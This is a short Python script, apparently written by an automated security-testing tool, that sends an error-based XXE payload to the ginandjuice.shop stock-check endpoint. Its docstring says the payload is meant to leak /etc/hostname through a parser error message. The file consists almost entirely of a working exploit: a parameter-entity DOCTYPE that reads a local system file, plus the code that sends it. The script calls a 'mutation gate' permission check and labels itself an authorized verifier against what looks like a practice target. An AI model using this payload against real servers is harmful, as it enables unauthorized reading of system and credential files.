"""One error-based XXE attempt: make the parser put /etc/hostname in an error.

External entities are clearly processed: storeId as a SYSTEM entity changes the
stock answer (632) while plain store 1 answers 56 and a missing file answers
716. The response never echoes a value, so the only in-band way to read bytes is
an error message that contains a path built from the file — the classic
parameter-entity trick. One request, harmless file, no out-of-band traffic.
"""
from __future__ import annotations

import json
import sys
import urllib.error
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))
from app import mutation  # noqa: E402

URL = "https://ginandjuice.shop/catalog/product/stock"
PAYLOAD = b'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
  <!ENTITY % file SYSTEM "file:///etc/hostname">
  <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///nonexistent-udjat/%file;'>">
  %eval;
  %exfil;
]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
'''

if not mutation.permit("POST", URL, PAYLOAD,
                       "XXE error-based: embed /etc/hostname in a parser error"):
    raise SystemExit("refused by the mutation gate")
req = urllib.request.Request(URL, data=PAYLOAD, method="POST",
                             headers={"Content-Type": "application/xml",
                                      "User-Agent": "Udjat/1.2 (authorized verifier)"})
try:
    with urllib.request.urlopen(req, timeout=25) as resp:
        status, text = resp.status, resp.read(4000).decode("utf-8", "replace")
except urllib.error.HTTPError as exc:
    status, text = exc.code, exc.read(4000).decode("utf-8", "replace")
print(status, len(text), repr(text[:400]))
Path("labs/real-world/gj-r12/xxe-error.json").write_text(
    json.dumps({"status": status, "body": text[:2000]}, indent=2), encoding="utf-8")
